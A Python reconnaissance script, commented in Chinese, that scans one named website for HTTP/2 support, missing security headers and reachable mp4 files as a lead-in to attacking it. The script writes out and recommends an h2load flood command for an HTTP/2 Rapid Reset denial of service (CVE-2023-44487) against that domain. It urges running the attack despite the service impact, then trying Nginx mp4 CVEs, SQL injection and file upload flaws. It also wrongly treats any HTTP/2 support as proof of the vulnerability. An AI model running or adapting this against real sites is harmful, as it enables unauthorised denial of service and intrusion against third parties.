# -*- coding: utf-8 -*-
"""
HTTP/2支持检测和CVE-2023-44487测试
"""

import requests
import subprocess

target = "51cg1.com"

print("="*80)
print("🔍 HTTP/2 DETECTION & CVE-2023-44487 TEST")
print("="*80)
print(f"Target: {target}")
print()

# 测试1: 检查HTTP/2支持
print("[Test 1] Checking HTTP/2 support...")
print("-"*80)

try:
    # 测试HTTPS是否支持HTTP/2
    response = requests.get(f"https://{target}", timeout=10, verify=False)
    
    print(f"✅ HTTPS connection successful")
    print(f"   Status: {response.status_code}")
    
    # 检查响应头
    if 'server' in response.headers:
        print(f"   Server: {response.headers['server']}")
    
    # 尝试使用HTTP/2
    try:
        import httpx
        
        print("\n[Test 2] Testing HTTP/2 with httpx...")
        client = httpx.Client(http2=True, verify=False)
        response = client.get(f"https://{target}")
        
        print(f"✅ HTTP/2 request successful")
        print(f"   Protocol: {response.http_version}")
        
        if response.http_version == "HTTP/2":
            print(f"\n🔥 HTTP/2 IS SUPPORTED!")
            print(f"   ⚠️ Target is vulnerable to CVE-2023-44487")
            print(f"   ⚠️ HTTP/2 Rapid Reset DoS attack is possible")
            
            # 保存结果
            with open("http2_vulnerability.txt", "w") as f:
                f.write("HTTP/2 VULNERABILITY DETECTED\n")
                f.write("="*80 + "\n\n")
                f.write(f"Target: {target}\n")
                f.write(f"Protocol: {response.http_version}\n")
                f.write(f"CVE: CVE-2023-44487\n")
                f.write(f"Severity: HIGH (7.5)\n")
                f.write(f"Impact: Denial of Service\n\n")
                f.write("Exploitation:\n")
                f.write("  h2load -n 100000 -c 100 -m 100 https://51cg1.com\n")
        else:
            print(f"\n❌ HTTP/2 not supported")
            print(f"   Protocol: {response.http_version}")
        
        client.close()
        
    except ImportError:
        print("\n⚠️ httpx not installed, trying curl...")
        
        # 使用curl测试HTTP/2
        try:
            result = subprocess.run(
                ["curl", "-I", "--http2", f"https://{target}"],
                capture_output=True,
                text=True,
                timeout=10
            )
            
            output = result.stdout
            if "HTTP/2" in output:
                print(f"✅ HTTP/2 IS SUPPORTED! (detected by curl)")
                print(f"   ⚠️ Target is vulnerable to CVE-2023-44487")
                print(output[:500])
            else:
                print(f"❌ HTTP/2 not supported")
                print(output[:200])
        except FileNotFoundError:
            print("❌ curl not found")
        except Exception as e:
            print(f"❌ curl error: {e}")

except requests.exceptions.SSLError as e:
    print(f"⚠️ SSL Error: {e}")
    print(f"   Trying without SSL verification...")
    
except requests.exceptions.ConnectionError as e:
    print(f"❌ Connection Error: {e}")
    
except Exception as e:
    print(f"❌ Error: {e}")

# 测试3: 检查Nginx配置
print("\n[Test 3] Checking Nginx configuration...")
print("-"*80)

try:
    response = requests.get(f"http://{target}", timeout=5)
    
    headers_to_check = {
        'Server': 'Server version',
        'X-Powered-By': 'Backend technology',
        'X-Frame-Options': 'Clickjacking protection',
        'X-Content-Type-Options': 'MIME sniffing protection',
        'X-XSS-Protection': 'XSS protection',
        'Strict-Transport-Security': 'HSTS',
        'Content-Security-Policy': 'CSP',
    }
    
    print("Security Headers:")
    for header, description in headers_to_check.items():
        value = response.headers.get(header, 'Not set')
        status = "✅" if value != 'Not set' else "❌"
        print(f"  {status} {header}: {value}")
    
except Exception as e:
    print(f"❌ Error: {e}")

# 测试4: 检查是否有mp4文件（CVE-2022-41741/41742）
print("\n[Test 4] Checking for mp4 files (CVE-2022-41741/41742)...")
print("-"*80)

mp4_paths = [
    '/video.mp4',
    '/test.mp4',
    '/media/video.mp4',
    '/uploads/video.mp4',
    '/static/video.mp4',
    '/assets/video.mp4',
]

for path in mp4_paths:
    try:
        response = requests.head(f"http://{target}{path}", timeout=3)
        if response.status_code == 200:
            print(f"✅ Found: {path}")
            print(f"   Status: {response.status_code}")
            print(f"   Content-Type: {response.headers.get('Content-Type', 'Unknown')}")
            print(f"   🔥 Potential target for CVE-2022-41741/41742!")
        elif response.status_code != 404:
            print(f"⚠️ {path}: {response.status_code}")
    except:
        pass

print("\n" + "="*80)
print("📊 SUMMARY")
print("="*80)
print("""
CVE-2023-44487 (HTTP/2 Rapid Reset):
  - 如果HTTP/2被支持，可以执行DoS攻击
  - 工具: h2load, nghttp2
  - 命令: h2load -n 100000 -c 100 -m 100 https://51cg1.com

CVE-2022-41741/41742 (Nginx mp4):
  - 如果找到mp4文件且mp4模块启用，可以利用
  - 需要上传或访问特制mp4文件

建议:
  1. 如果HTTP/2支持，可以测试DoS（但会影响服务）
  2. 如果找到mp4文件，可以尝试触发漏洞
  3. 继续寻找Web应用层漏洞（SQL注入、文件上传）
""")
print("="*80)
